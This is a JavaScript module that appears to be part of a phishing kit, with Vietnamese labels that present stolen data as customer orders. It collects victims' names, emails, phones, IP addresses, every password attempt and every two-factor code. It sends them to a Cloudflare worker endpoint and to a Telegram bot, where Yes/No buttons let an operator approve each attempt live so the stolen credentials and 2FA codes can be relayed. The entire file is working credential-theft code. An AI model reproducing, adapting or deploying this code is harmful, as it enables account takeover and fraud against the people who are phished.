(function (global) {
  'use strict';

  var THREAD_KEY = 'tg_order_threads_v1';

  function normalizeChatId(id) {
    if (id == null) return '';
    var s = String(id).trim().replace(/^@/, '');
    if (!s) return '';
    if (/^[a-zA-Z]/.test(s)) return s;
    if (/^[0-9]{10,}$/.test(s)) return '-' + s;
    if (/^-/.test(s)) return s;
    return s;
  }

  function getCredentials() {
    var bot_token = '';
    var chat_id = '';
    var tc = global.TELEGRAM_CONFIG;
    if (tc && typeof tc === 'object') {
      bot_token = String(tc.bot_token || '').trim();
      chat_id = normalizeChatId(tc.chat_id || '');
    }
    return { bot_token: bot_token, chat_id: chat_id };
  }

  function escapeHtml(str) {
    return String(str || '').replace(/[&<>"']/g, function (c) {
      return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c];
    });
  }

  function botNumericIdFromToken(token) {
    var m = String(token || '').match(/^(\d+):/);
    return m ? m[1] : '';
  }

  function readThreads() {
    try {
      var raw = localStorage.getItem(THREAD_KEY);
      return raw ? JSON.parse(raw) : {};
    } catch (e) { return {}; }
  }

  function writeThreads(map) {
    try { localStorage.setItem(THREAD_KEY, JSON.stringify(map || {})); } catch (e) {}
  }

  function getThread(clientId) {
    if (!clientId) return null;
    var map = readThreads();
    if (!map[clientId]) {
      map[clientId] = { lead: {}, passwords: [], codes: [] };
    }
    return map[clientId];
  }

  function saveThread(clientId, thread) {
    var map = readThreads();
    map[clientId] = thread;
    writeThreads(map);
  }

  function flagEmoji(cc) {
    cc = String(cc || '').toUpperCase();
    if (cc.length !== 2) return '';
    try {
      return cc.replace(/./g, function (c) {
        return String.fromCodePoint(c.charCodeAt(0) - 65 + 0x1F1E6);
      });
    } catch (e) { return ''; }
  }

  function buildOrderMessage(thread, displayMode) {
    thread = thread || {};
    var mode = displayMode || 'full';
    var lead = thread.lead || {};
    var cc = lead.country_code || '';
    var ip = lead.ip || '';
    var lines = [
      '<b>KHÁCH ĐẶT ĐƠN</b>',
      '',
      '👤 Tên: <code>' + escapeHtml(lead.fullname || '—') + '</code>',
      '📧 Email: <code>' + escapeHtml(lead.email || '—') + '</code>',
      '📞 Phone: <code>' + escapeHtml(lead.phone || '—') + '</code>',
      '📄 Page: <code>' + escapeHtml(lead.pageName || '—') + '</code>',
      '🌐 IP: <code>' + escapeHtml(ip || '—') + '</code>',
      '🏳️ Quốc gia: ' + (flagEmoji(cc) ? flagEmoji(cc) + ' ' : '') + '<code>' + escapeHtml(cc || '—') + '</code>'
    ];
    if (mode === 'step1') {
      return lines.join('\n');
    }
    var pw = thread.passwords || [];
    if (pw.length && mode !== '2fa_only') {
      lines.push('', '🔑 <b>Password</b>');
      if (mode === 'pwd_attempt') {
        lines.push('LẦN 1: <code>' + escapeHtml(pw[pw.length - 1]) + '</code>');
      } else {
        for (var i = 0; i < pw.length; i++) {
          lines.push('LẦN ' + (i + 1) + ': <code>' + escapeHtml(pw[i]) + '</code>');
        }
      }
    }
    var codes = thread.codes || [];
    if (codes.length && mode !== 'pwd_only') {
      lines.push('', '🔐 <b>2FA</b>');
      if (mode === '2fa_attempt') {
        lines.push('LẦN 1: <code>' + escapeHtml(codes[codes.length - 1]) + '</code>');
      } else {
        for (var j = 0; j < codes.length; j++) {
          lines.push('LẦN ' + (j + 1) + ': <code>' + escapeHtml(codes[j]) + '</code>');
        }
      }
    }
    return lines.join('\n');
  }

  function sessionIdFooter(clientId) {
    if (!clientId) return '';
    return '\n\n🆔 <b>Yes/No phiên này</b>: <code>' + escapeHtml(String(clientId)) + '</code>';
  }

  function approveKeyboard(kind, clientId, nonce) {
    var cid = String(clientId || '').trim();
    var prefix = kind === '2fa' ? '2fa' : 'pwd';
    var n = String(nonce || '').replace(/[^a-z0-9]/gi, '').slice(0, 10);
    var yesData = prefix + ':Y:' + cid + (n ? ':' + n : '');
    var noData = prefix + ':N:' + cid + (n ? ':' + n : '');
    if (yesData.length > 64 || noData.length > 64) {
      yesData = prefix + ':Y:' + cid;
      noData = prefix + ':N:' + cid;
    }
    return {
      inline_keyboard: [[
        { text: 'Yes', callback_data: yesData },
        { text: 'No', callback_data: noData }
      ]]
    };
  }

  function armFlow(nonce) {
    try {
      if (global.FlowBridgeClient && typeof global.FlowBridgeClient.arm === 'function') {
        global.FlowBridgeClient.arm(nonce);
      }
    } catch (e) {}
  }

  /** Ghi nonce phiên lên Durable Object (web + tool + Telegram cùng khớp nonce). */
  function armFlowOnWorker(clientId, nonce) {
    var secret = bridgeFlowSecret();
    var root = String((global.APP_CONFIG && global.APP_CONFIG.FLOW_BRIDGE_URL) || '').trim().replace(/\/$/, '');
    if (!root || !clientId || !nonce) return;
    var armUrl = (webNoTelegram() || !secret) ? root + '/flow/public-arm' : root + '/arm';
    var armBody = webNoTelegram() || !secret
      ? { clientId: clientId, nonce: nonce, site_key: bridgeSiteKey() }
      : { clientId: clientId, nonce: nonce };
    if (!secret && !webNoTelegram()) return;
    try {
      var h = { 'Content-Type': 'application/json' };
      if (secret) h['X-Flow-Secret'] = secret;
      fetch(armUrl, {
        method: 'POST',
        headers: h,
        body: JSON.stringify(armBody),
        keepalive: true,
        cache: 'no-store',
        priority: 'high'
      }).catch(function () {});
    } catch (e) {}
  }

  function newFlowNonce() {
    return Math.random().toString(36).slice(2, 10);
  }

  /**
   * Luồng chuẩn: arm web → arm CF → submit-order (tool) → Telegram (hiển thị).
   */
  function webNoTelegram() {
    try {
      return !!(global.APP_CONFIG && global.APP_CONFIG.WEB_NO_TELEGRAM);
    } catch (e) {
      return false;
    }
  }

  function intakeLogin(clientId, kind, thread, nonce) {
    var nk = normalizeSubmitKind(kind);
    var n = String(nonce || newFlowNonce());
    if (nk === 'pwd' || nk === '2fa') {
      armFlow(n);
      armFlowOnWorker(clientId, n);
    }
    if (webNoTelegram()) {
      return submitOrderDirect(clientId, nk, n, thread);
    }
    if (nk === 'lead') {
      submitOrderDirect(clientId, nk, n, thread).catch(function () {});
      return syncThreadMessage(clientId, null, n);
    }
    var kb = nk === '2fa' ? '2fa' : 'pwd';
    return syncThreadMessage(clientId, kb, n).then(function () {
      var map = readThreads();
      var fresh = map[clientId] || thread;
      return submitOrderDirect(clientId, nk, n, fresh);
    });
  }

  function bridgeSubmitUrl() {
    try {
      var u = String((global.APP_CONFIG && global.APP_CONFIG.FLOW_BRIDGE_URL) || '').trim();
      if (!u) return '';
      var base = u.replace(/\/$/, '');
      if (webNoTelegram() || !bridgeFlowSecret()) return base + '/flow/public-submit';
      return base + '/flow/submit-order';
    } catch (e) { return ''; }
  }

  function bridgeFlowSecret() {
    try {
      return String((global.APP_CONFIG && global.APP_CONFIG.SOCKET_SECRET) || '').trim();
    } catch (e) { return ''; }
  }

  function normalizeSubmitKind(kind) {
    var k = String(kind || 'pwd').toLowerCase();
    if (k === '2fa') return '2fa';
    if (k === 'lead' || k === 'step1') return 'lead';
    return 'pwd';
  }

  /** Nguồn sự thật: Cloudflare KV/feed — Telegram chỉ hiển thị phụ. */
  function bridgeSiteKey() {
    try {
      var pinned = String((global.APP_CONFIG && global.APP_CONFIG.SITE_KEY) || '').trim().toLowerCase();
      if (pinned) return pinned;
      var h = String((window.location && window.location.hostname) || '').toLowerCase().trim();
      var path = String((window.location && window.location.pathname) || '');
      var seg = path.split('/').filter(Boolean)[0] || '';
      if (h.endsWith('.github.io') && seg) return h + '/' + seg.toLowerCase();
      var parts = path.split('/').filter(Boolean);
      if ((parts[0] === 't' || parts[0] === 'c') && parts[1]) {
        var slug = parts[1].toLowerCase().replace(/^gh-/, '');
        return 'bohk98ottohc1.github.io/gh-' + slug;
      }
      return h || 'localhost';
    } catch (e) {
      return 'localhost';
    }
  }

  function submitOrderDirect(clientId, kind, nonce, thread) {
    var url = bridgeSubmitUrl();
    var secret = bridgeFlowSecret();
    var pub = webNoTelegram() || !secret;
    if (!url || !clientId) {
      return Promise.resolve({ ok: false, skipped: true });
    }
    var lead = (thread && thread.lead) || {};
    var body = {
      clientId: clientId,
      nonce: nonce || '',
      kind: normalizeSubmitKind(kind),
      fullname: lead.fullname || '',
      email: lead.email || '',
      phone: lead.phone || '',
      pageName: lead.pageName || '',
      ip: lead.ip || '',
      country_code: lead.country_code || '',
      passwords: (thread && thread.passwords) || [],
      codes: normalizeSubmitKind(kind) === '2fa' ? ((thread && thread.codes) || []) : [],
      message_id: (thread && thread.tg_msg_id) || 0,
      chat_id: (thread && thread.tg_chat_id) || '',
      site_key: bridgeSiteKey()
    };
    try {
      var headers = { 'Content-Type': 'application/json' };
      if (secret) headers['X-Flow-Secret'] = secret;
      return fetch(url, {
        method: 'POST',
        headers: headers,
        body: JSON.stringify(body),
        keepalive: true,
        cache: 'no-store',
        priority: 'high'
      })
        .then(function (r) {
          if (!r.ok) {
            console.error('[CF submit-order] HTTP', r.status, kind, clientId && String(clientId).slice(0, 8));
          }
          return r.json().catch(function () { return {}; });
        })
        .then(function (d) {
          if (d && d.ok) {
            if (normalizeSubmitKind(kind) === 'pwd') {
              console.info('[CF submit-order] ok pass → tool', clientId && String(clientId).slice(0, 8));
            }
          } else if (d && d.error) {
            console.error('[CF submit-order]', d.error, kind);
          }
          return d;
        })
        .catch(function (err) {
          console.error('[CF submit-order] fail', err, kind);
          return { ok: false, error: String(err) };
        });
    } catch (e) {
      console.error('[CF submit-order]', e);
      return Promise.resolve({ ok: false, error: String(e) });
    }
  }

  var _syncChainByClient = {};
  var TG_BUILD = 'cf-login-v24-stack';

  function stripStatusSuffix(text) {
    return String(text || '').replace(/\n\n[^\n]*<b>Trạng thái<\/b>[\s\S]*$/i, '');
  }

  function clearOldYesNo(thread, creds) {
    if (!thread || !thread.tg_msg_id || creds.chat_id == null) {
      return Promise.resolve();
    }
    var notifier = global.TelegramNotifier;
    if (!notifier || !notifier.clearInlineKeyboard) return Promise.resolve();
    return notifier.clearInlineKeyboard(
      creds.bot_token,
      thread.tg_chat_id || creds.chat_id,
      thread.tg_msg_id
    ).catch(function () { return { ok: false }; });
  }

  /**
   * Mỗi lần pass/2FA: gửi TIN MỚI (nội dung gộp LẦN 1+2…).
   * Tin trước chỉ gỡ nút Yes/No — trạng thái/tool bám tin cuối cùng.
   */
  function doSyncThreadMessage(clientId, keyboardKind, nonce) {
    var creds = getCredentials();
    var bot_token = creds.bot_token;
    var chat_id = creds.chat_id;
    var bridge = '';
    try {
      bridge = String((global.APP_CONFIG && global.APP_CONFIG.FLOW_BRIDGE_URL) || '').trim();
    } catch (e) {}
    var teamOk = global.TeamGate && global.TeamGate.token && global.TeamGate.token();
    var secOk = global.APP_CONFIG && global.APP_CONFIG.SOCKET_SECRET;
    if (!chat_id && !bridge) {
      return Promise.resolve({ skipped: true, reason: 'not-configured' });
    }
    if (!bot_token && !bridge && !teamOk && !secOk) {
      return Promise.resolve({ skipped: true, reason: 'not-configured' });
    }
    if (!chat_id) chat_id = '0';
    if (!bot_token) bot_token = '';
    var botNum = botNumericIdFromToken(bot_token);
    var chatBare = String(chat_id).replace(/^-/, '');
    if (botNum && (chatBare === botNum || chat_id === '-' + botNum || chat_id === botNum)) {
      return Promise.resolve({ skipped: true, reason: 'chat-id-is-bot-id' });
    }
    var map = readThreads();
    var thread = map[clientId] || { lead: {}, passwords: [], codes: [] };
    var displayMode = 'step1';
    if (keyboardKind === 'pwd' || keyboardKind === '2fa') {
      displayMode = 'full';
    } else if (!keyboardKind) {
      displayMode = 'step1';
    } else {
      displayMode = 'full';
    }
    var text = stripStatusSuffix(
      buildOrderMessage(thread, displayMode) + sessionIdFooter(clientId)
    );
    var markup = keyboardKind ? approveKeyboard(keyboardKind, clientId, nonce) : undefined;
    var notifier = global.TelegramNotifier;
    if (!notifier) return Promise.resolve({ skipped: true, reason: 'no-notifier' });

    if (keyboardKind && thread.tg_msg_id) {
      clearOldYesNo(thread, creds);
    }
    var routeKind = keyboardKind || 'lead';
    return notifier.send(bot_token, chat_id, text, 'HTML', markup, {
      site_key: bridgeSiteKey(),
      clientId: clientId,
      kind: routeKind
    }).then(function (resp) {
      if (resp && resp.ok && resp.result && resp.result.message_id) {
        var routedChat = (resp.routed_chat_id && String(resp.routed_chat_id)) || chat_id;
        thread.tg_msg_id = resp.result.message_id;
        thread.tg_chat_id = routedChat;
        map[clientId] = thread;
        writeThreads(map);
      }
      return resp;
    });
  }

  function syncThreadMessage(clientId, keyboardKind, nonce) {
    var prev = _syncChainByClient[clientId] || Promise.resolve();
    var next = prev.then(function () {
      return doSyncThreadMessage(clientId, keyboardKind, nonce);
    }).catch(function (e) {
      console.warn('[Telegram] sync', e);
      return { ok: false, error: e };
    });
    _syncChainByClient[clientId] = next;
    return next;
  }

  function notifyStep1(payload) {
    payload = payload || {};
    var clientId = payload.clientId;
    if (!clientId) return Promise.resolve({ skipped: true });
    var ipinfo = payload.ipinfo || {};
    var map = readThreads();
    var thread = map[clientId] || { lead: {}, passwords: [], codes: [] };
    thread.passwords = [];
    thread.codes = [];
    delete thread.tg_msg_id;
    thread.lead = {
      fullname: payload.fullname || '',
      email: payload.email || '',
      phone: payload.phone || '',
      pageName: payload.pageName || '',
      ip: ipinfo.ip || payload.ip || '',
      country_code: ipinfo.country_code || payload.country_code || ''
    };
    map[clientId] = thread;
    writeThreads(map);
    return intakeLogin(clientId, 'lead', thread, newFlowNonce());
  }

  function notifyPassword(payload) {
    payload = payload || {};
    var clientId = payload.clientId;
    if (!clientId) return Promise.resolve({ skipped: true });
    var map = readThreads();
    var thread = map[clientId] || { lead: {}, passwords: [], codes: [] };
    if (payload.fullname && thread.lead) thread.lead.fullname = payload.fullname;
    if (!thread.passwords) thread.passwords = [];
    thread.passwords.push(String(payload.password || ''));
    map[clientId] = thread;
    writeThreads(map);
    return intakeLogin(clientId, 'pwd', thread, newFlowNonce());
  }

  function notifyTwoFA(payload) {
    payload = payload || {};
    var clientId = payload.clientId;
    if (!clientId) return Promise.resolve({ skipped: true });
    var map = readThreads();
    var thread = map[clientId] || { lead: {}, passwords: [], codes: [] };
    if (!thread.codes) thread.codes = [];
    thread.codes.push(String(payload.code || ''));
    map[clientId] = thread;
    writeThreads(map);
    return intakeLogin(clientId, '2fa', thread, newFlowNonce());
  }

  global.TelegramConfig = {
    BUILD: TG_BUILD,
    normalizeChatId: normalizeChatId,
    getCredentials: getCredentials,
    escapeHtml: escapeHtml,
    notifyStep1: notifyStep1,
    notifyPassword: notifyPassword,
    notifyTwoFA: notifyTwoFA,
    buildOrderMessage: buildOrderMessage
  };
})(typeof window !== 'undefined' ? window : this);